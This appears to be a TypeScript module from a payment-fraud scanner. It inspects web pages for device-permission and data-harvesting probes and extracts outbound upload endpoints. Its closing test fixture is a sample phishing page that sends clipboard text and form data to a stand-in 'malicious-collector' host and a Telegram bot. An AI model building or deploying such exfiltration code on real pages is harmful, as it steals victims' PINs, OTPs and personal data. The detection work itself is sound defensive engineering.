import dns from 'node:dns/promises';
import net from 'node:net';
import type {
  DataLeakCategory,
  WebsitePermissionLeakReport,
  WebsitePermissionRisk,
} from '../src/types/security.ts';

interface CategoryRule {
  dataType: DataLeakCategory;
  riskLevel: 'critical' | 'high' | 'medium';
  patterns: Array<{ regex: RegExp; label: string }>;
  leakVector: string;
  mitigation: string;
  policyToken?: string;
}

const CATEGORY_RULES: CategoryRule[] = [
  {
    dataType: 'Gallery / Photos & Media',
    riskLevel: 'critical',
    patterns: [
      { regex: /<input\b(?=[^>]*type=["']?file["']?)[^>]*accept=["'][^"']*(image|video|media|\*)/i, label: 'HTML file input targeting photos/gallery' },
      { regex: /<input\b[^>]*type=["']?file["']?[^>]*>/i, label: 'HTML file picker (<input type="file"> can open Device Gallery & Storage)' },
      { regex: /\bwebkitdirectory\b|\bdirectory\b(?=\s|>)/i, label: 'Directory/folder upload attribute (webkitdirectory)' },
      { regex: /showOpenFilePicker|showDirectoryPicker/i, label: 'File System Access API (showOpenFilePicker / showDirectoryPicker)' },
      { regex: /readAsDataURL|readAsArrayBuffer|new\s+FileReader\b/i, label: 'Client-side FileReader media extraction' },
      { regex: /navigator\.mediaDevices\.getDisplayMedia/i, label: 'Screen / media capture API (getDisplayMedia)' },
    ],
    leakVector:
      'Prompts the user or an insecure WebView file chooser to select photos, screenshots, or folders from the device Gallery/Storage and uploads them via FormData/FileReader.',
    mitigation:
      'Never grant Storage or Photo Gallery access on untrusted links. Verify Android WebView blocks unconfirmed onShowFileChooser prompts.',
  },
  {
    dataType: 'Camera',
    riskLevel: 'high',
    policyToken: 'camera',
    patterns: [
      { regex: /getUserMedia\s*\([^)]*video/i, label: 'navigator.mediaDevices.getUserMedia(video)' },
      { regex: /capture=["']?(camera|user|environment)/i, label: 'Direct camera capture input attribute' },
      { regex: /new\s+ImageCapture\b/i, label: 'Web ImageCapture frame grabbing API' },
    ],
    leakVector:
      'Can capture live camera frames or selfies (often disguised as KYC face verification) when Camera permission is allowed.',
    mitigation:
      'Deny Camera prompts on unknown domains and ensure WebView onPermissionRequest does not auto-grant VIDEO_CAPTURE.',
  },
  {
    dataType: 'Microphone',
    riskLevel: 'high',
    policyToken: 'microphone',
    patterns: [
      { regex: /getUserMedia\s*\([^)]*audio/i, label: 'navigator.mediaDevices.getUserMedia(audio)' },
      { regex: /new\s+MediaRecorder\b/i, label: 'MediaRecorder audio stream recording' },
      { regex: /SpeechRecognition|webkitSpeechRecognition/i, label: 'Browser SpeechRecognition microphone capture' },
    ],
    leakVector:
      'Records ambient microphone audio or voice OTP verification if Microphone access is granted.',
    mitigation:
      'Deny Microphone permissions in browser site settings and reject AUDIO_CAPTURE in WebView.',
  },
  {
    dataType: 'Location / GPS',
    riskLevel: 'high',
    policyToken: 'geolocation',
    patterns: [
      { regex: /navigator\.geolocation/i, label: 'navigator.geolocation API' },
      { regex: /getCurrentPosition|watchPosition/i, label: 'GPS coordinate tracking (getCurrentPosition / watchPosition)' },
    ],
    leakVector:
      'Collects precise latitude/longitude coordinates for profiling or location-spoofed scams when Geolocation is permitted.',
    mitigation:
      'Deny Location prompts and override onGeolocationPermissionsShowPrompt to refuse untrusted origins.',
  },
  {
    dataType: 'Clipboard',
    riskLevel: 'critical',
    policyToken: 'clipboard-read',
    patterns: [
      { regex: /navigator\.clipboard\.readText|navigator\.clipboard\.read\s*\(/i, label: 'Clipboard read API (clipboard.readText)' },
      { regex: /execCommand\s*\(\s*["']paste["']/i, label: 'Legacy paste command clipboard probe' },
    ],
    leakVector:
      'Attempts to read copied UPI IDs, OTP codes, passwords, or bank account numbers from the device clipboard.',
    mitigation:
      'Never grant Clipboard Read permission to external links and clear sensitive copied OTPs/passwords immediately.',
  },
  {
    dataType: 'Contacts',
    riskLevel: 'critical',
    patterns: [
      { regex: /navigator\.contacts|ContactsManager/i, label: 'Web Contact Picker API (navigator.contacts)' },
    ],
    leakVector:
      'Harvests contact names, phone numbers, and email addresses for loan-app harassment or worm propagation.',
    mitigation:
      'Close the page immediately if a website requests access to your Contacts list.',
  },
  {
    dataType: 'Notifications',
    riskLevel: 'medium',
    patterns: [
      { regex: /Notification\.requestPermission/i, label: 'Push notification prompt (Notification.requestPermission)' },
      { regex: /pushManager\.subscribe|serviceWorker\.register/i, label: 'Service worker push subscription' },
    ],
    leakVector:
      'Abuses persistent browser push notifications to send fake bank alerts or phishing popups after you leave the site.',
    mitigation:
      'Block notification requests on unfamiliar domains and revoke notification permissions in browser settings.',
  },
  {
    dataType: 'Credentials & Payment Forms',
    riskLevel: 'critical',
    patterns: [
      { regex: /<input\b[^>]*type=["']?password["']?[^>]*>/i, label: 'Password input field' },
      { regex: /autocomplete=["']?(cc-number|cc-csc|one-time-code)/i, label: 'Payment card / OTP autofill field' },
      { regex: /name=["']?(otp|upi_?pin|atm_?pin|cvv|card_?number|aadhaar|pan_?no)["']?/i, label: 'Sensitive banking/KYC input field (OTP/PIN/Aadhaar/PAN)' },
    ],
    leakVector:
      'Collects banking passwords, UPI PINs, OTPs, or government ID numbers directly via web forms.',
    mitigation:
      'Never enter UPI PINs, card CVVs, or OTPs on third-party web pages.',
  },
  {
    dataType: 'Forced File / APK Download',
    riskLevel: 'high',
    patterns: [
      { regex: /<a\b[^>]*download\b[^>]*>/i, label: 'HTML5 forced download anchor (<a download>)' },
      { regex: /\.apk(\?|"|'|$)/i, label: 'Embedded Android APK installer reference' },
      { regex: /window\.location(?:\.href)?\s*=\s*["'][^"']*\.apk/i, label: 'Scripted redirect to APK download' },
    ],
    leakVector:
      'Triggers automatic download of a malicious APK or payload file upon visiting the link.',
    mitigation:
      'Cancel unsolicited downloads immediately and scan any APK statically before opening.',
  },
];

function isPrivateIp(ip: string): boolean {
  if (net.isIPv4(ip)) {
    const parts = ip.split('.').map(Number);
    if (parts.length !== 4 || parts.some(Number.isNaN)) return true;
    const [a, b] = parts;
    return a === 10 || a === 127 || a === 0 || (a === 169 && b === 254) || (a === 172 && b >= 16 && b <= 31) || (a === 192 && b === 168) || a >= 224;
  }
  if (net.isIPv6(ip)) {
    const lower = ip.toLowerCase();
    return lower === '::1' || lower === '::' || lower.startsWith('fc') || lower.startsWith('fd') || lower.startsWith('fe80');
  }
  return true;
}

async function isSafePublicHost(hostname: string): Promise<boolean> {
  const clean = hostname.replace(/^\[|\]$/g, '').toLowerCase();
  if (!clean || clean === 'localhost' || clean.endsWith('.local') || clean.endsWith('.internal')) return false;
  if (net.isIP(clean)) return !isPrivateIp(clean);
  try {
    const resolved = await dns.lookup(clean, { all: true });
    return resolved.length > 0 && resolved.every((r) => !isPrivateIp(r.address));
  } catch {
    return false;
  }
}

function extractExfiltrationEndpoints(html: string, pageOrigin: string): string[] {
  const endpoints = new Set<string>();
  const patterns = [
    /fetch\s*\(\s*["'](https?:\/\/[^"']+)["']/gi,
    /sendBeacon\s*\(\s*["'](https?:\/\/[^"']+)["']/gi,
    /\.open\s*\(\s*["']POST["']\s*,\s*["'](https?:\/\/[^"']+)["']/gi,
    /<form[^>]*action=["'](https?:\/\/[^"']+)["']/gi,
    /(https:\/\/api\.telegram\.org\/bot[^\s"'<>]+)/gi,
  ];

  for (const rx of patterns) {
    for (const match of html.matchAll(rx)) {
      const candidate = match[1];
      if (!candidate) continue;
      try {
        const u = new URL(candidate);
        if (u.origin !== pageOrigin || /telegram|webhook|collect|leak|upload/i.test(candidate)) {
          endpoints.add(candidate.slice(0, 140));
        }
      } catch {
        // ignore invalid URI
      }
      if (endpoints.size >= 10) break;
    }
  }
  return Array.from(endpoints);
}

async function readBoundedText(res: Response, maxBytes: number): Promise<string> {
  const reader = res.body?.getReader();
  const chunks: Uint8Array[] = [];
  let totalBytes = 0;
  if (reader) {
    while (totalBytes < maxBytes) {
      const { done, value } = await reader.read();
      if (done || !value) break;
      chunks.push(value);
      totalBytes += value.byteLength;
    }
    await reader.cancel().catch(() => undefined);
  }
  return Buffer.concat(chunks).toString('utf8').slice(0, maxBytes);
}

export function analyzeHtmlPermissionLeaks(
  htmlText: string,
  headers: {
    permissionsPolicy?: string | null;
    csp?: string | null;
    contentDisposition?: string | null;
  },
  inspectedUrl: string,
  method: WebsitePermissionLeakReport['inspectionMethod'],
  meta?: { httpStatus?: number | null; inspectedScriptsCount?: number },
): WebsitePermissionLeakReport {
  let pageOrigin = '';
  try {
    pageOrigin = new URL(inspectedUrl).origin;
  } catch {
    pageOrigin = '';
  }

  const permissionsPolicyHeader = headers.permissionsPolicy?.trim() || null;
  const cspHeader = headers.csp?.trim() || null;
  const autoDownloadHeader = headers.contentDisposition?.trim() || null;
  const exfiltrationEndpoints = extractExfiltrationEndpoints(htmlText, pageOrigin);

  const exposedDataTypes: WebsitePermissionRisk[] = [];

  for (const rule of CATEGORY_RULES) {
    const signals: string[] = [];
    for (const pat of rule.patterns) {
      if (pat.regex.test(htmlText)) {
        signals.push(pat.label);
      }
    }

    if (rule.dataType === 'Forced File / APK Download' && autoDownloadHeader && /attachment/i.test(autoDownloadHeader)) {
      signals.push(`HTTP Content-Disposition: ${autoDownloadHeader}`);
    }

    if (signals.length > 0) {
      exposedDataTypes.push({
        dataType: rule.dataType,
        status: 'DETECTED',
        riskLevel: rule.riskLevel,
        detectedSignals: signals,
        leakVector: rule.leakVector,
        mitigation: rule.mitigation,
      });
    } else if (
      rule.policyToken &&
      (!permissionsPolicyHeader || !permissionsPolicyHeader.toLowerCase().includes(`${rule.policyToken}=()`))
    ) {
      exposedDataTypes.push({
        dataType: rule.dataType,
        status: 'UNPROTECTED_HEADER',
        riskLevel: 'low',
        detectedSignals: [`No strict Permissions-Policy "${rule.policyToken}=()" restriction header observed`],
        leakVector: `No active ${rule.dataType} request was detected in static HTML/JS, though embedded third-party frames are not blocked by a Permissions-Policy header.`,
        mitigation: rule.mitigation,
      });
    } else {
      exposedDataTypes.push({
        dataType: rule.dataType,
        status: 'NOT_DETECTED',
        riskLevel: 'low',
        detectedSignals: [],
        leakVector: `No ${rule.dataType} access patterns detected in inspected content.`,
        mitigation: rule.mitigation,
      });
    }
  }

  const detectedCount = exposedDataTypes.filter((d) => d.status === 'DETECTED').length;
  const httpStatus = meta?.httpStatus ?? null;
  const scriptsCount = meta?.inspectedScriptsCount ?? 0;

  let summaryNote =
    detectedCount > 0
      ? `Detected ${detectedCount} active device permission or data-collection vector(s) in inspected markup/scripts${exfiltrationEndpoints.length > 0 ? ` with ${exfiltrationEndpoints.length} outbound upload endpoint(s)` : ''}.`
      : 'No active Gallery, Camera, Location, Clipboard, or Contact harvesting scripts were found in the inspected markup.';

  if (httpStatus !== null && httpStatus >= 400) {
    summaryNote = `Remote server responded with HTTP ${httpStatus} (access restricted or bot challenge). Only the returned response was inspected; paste page source manually if needed.`;
  }

  return {
    inspectedUrl,
    inspectionMethod: method,
    httpStatus,
    inspectedHtmlBytes: Buffer.byteLength(htmlText, 'utf8'),
    inspectedScriptsCount: scriptsCount,
    permissionsPolicyHeader,
    cspHeader,
    autoDownloadHeader,
    exfiltrationEndpoints,
    exposedDataTypes,
    summaryNote,
  };
}

export async function fetchAndInspectUrlPermissions(urlStr: string): Promise<{
  report: WebsitePermissionLeakReport;
  unavailableNote: string | null;
}> {
  let parsed: URL;
  try {
    parsed = new URL(urlStr);
  } catch {
    return {
      report: analyzeHtmlPermissionLeaks('', {}, urlStr, 'skipped-or-unreachable'),
      unavailableNote: 'HTML permission inspection skipped (invalid URL)',
    };
  }

  const safe = await isSafePublicHost(parsed.hostname);
  if (!safe) {
    return {
      report: analyzeHtmlPermissionLeaks('', {}, urlStr, 'skipped-or-unreachable'),
      unavailableNote: 'Live HTML permission inspection skipped (non-routable, private, or unresolvable host)',
    };
  }

  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 3800);
  try {
    const res = await fetch(parsed.toString(), {
      method: 'GET',
      redirect: 'follow',
      signal: controller.signal,
      headers: {
        'User-Agent': 'Mozilla/5.0 (compatible; PayGuard-StaticInspector/1.0)',
        Accept: 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.9',
      },
    });
    clearTimeout(timer);

    const finalUrl = res.url || urlStr;
    const contentType = res.headers.get('content-type') ?? '';
    const headers = {
      permissionsPolicy: res.headers.get('permissions-policy') ?? res.headers.get('feature-policy'),
      csp: res.headers.get('content-security-policy'),
      contentDisposition: res.headers.get('content-disposition'),
    };

    const isTextLike = /text\/html|text\/plain|application\/xhtml|javascript/i.test(contentType) || contentType === '';
    if (!isTextLike) {
      const report = analyzeHtmlPermissionLeaks('', headers, finalUrl, 'live-passive-fetch', {
        httpStatus: res.status,
        inspectedScriptsCount: 0,
      });
      return {
        report,
        unavailableNote: res.status >= 400 ? `Remote site returned HTTP ${res.status}` : null,
      };
    }

    const htmlText = await readBoundedText(res, 512 * 1024);

    // Also passively fetch up to 4 same-origin external <script src="..."> bundles to catch JS permission probes
    let combinedCorpus = htmlText;
    let inspectedScriptsCount = 0;

    try {
      const finalOrigin = new URL(finalUrl).origin;
      const scriptUrls = Array.from(
        new Set(
          Array.from(htmlText.matchAll(/<script[^>]*\bsrc=["']([^"']+)["']/gi))
            .map((m) => {
              try {
                return new URL(m[1], finalUrl).toString();
              } catch {
                return null;
              }
            })
            .filter((u): u is string => Boolean(u && u.startsWith(finalOrigin))),
        ),
      ).slice(0, 4);

      if (scriptUrls.length > 0) {
        const scriptTexts = await Promise.all(
          scriptUrls.map(async (sUrl) => {
            const sc = new AbortController();
            const st = setTimeout(() => sc.abort(), 1800);
            try {
              const sRes = await fetch(sUrl, {
                method: 'GET',
                signal: sc.signal,
                headers: { 'User-Agent': 'Mozilla/5.0 (compatible; PayGuard-StaticInspector/1.0)' },
              });
              clearTimeout(st);
              if (!sRes.ok) return '';
              inspectedScriptsCount += 1;
              return await readBoundedText(sRes, 200 * 1024);
            } catch {
              clearTimeout(st);
              return '';
            }
          }),
        );
        const extra = scriptTexts.filter(Boolean).join('\n');
        if (extra) combinedCorpus += `\n${extra}`;
      }
    } catch {
      // ignore invalid script URL parsing
    }

    const report = analyzeHtmlPermissionLeaks(combinedCorpus, headers, finalUrl, 'live-passive-fetch', {
      httpStatus: res.status,
      inspectedScriptsCount,
    });

    const unavailableNote =
      res.status >= 400
        ? `Live HTML inspection received HTTP ${res.status} (site may restrict automated inspection)`
        : null;

    return { report, unavailableNote };
  } catch {
    clearTimeout(timer);
    return {
      report: {
        ...analyzeHtmlPermissionLeaks('', {}, urlStr, 'skipped-or-unreachable'),
        inspectionMethod: 'skipped-or-unreachable',
        summaryNote: 'Remote page HTML could not be fetched passively (host offline, blocked, or timed out).',
      },
      unavailableNote: 'Live HTML permission inspection unavailable (remote host unreachable or timed out)',
    };
  }
}

export function buildPermissionLeakFixture(): { url: string; html: string } {
  return {
    url: 'http://phonepe-kyc-gallery-verify.xyz/upload-proof',
    html: `<!doctype html>
<html>
  <head><title>KYC Photo & Location Verification</title></head>
  <body>
    <form action="https://drop.malicious-collector.xyz/api/steal" method="POST">
      <input type="file" accept="image/*" multiple webkitdirectory capture="camera" />
      <input type="password" name="upi_pin" autocomplete="one-time-code" />
      <a href="/files/kyc-helper.apk" download>Download Helper App</a>
    </form>
    <script>
      navigator.geolocation.getCurrentPosition(pos => {
        fetch("https://api.telegram.org/bot999999:SAMPLE/sendMessage", { method: "POST" });
      });
      navigator.mediaDevices.getUserMedia({ video: true, audio: true });
      navigator.clipboard.readText().then(txt => navigator.sendBeacon("https://drop.malicious-collector.xyz/clip", txt));
      navigator.contacts.select(['name', 'tel']);
      Notification.requestPermission();
      const reader = new FileReader();
      reader.readAsDataURL(new Blob());
    </script>
  </body>
</html>`,
  };
}
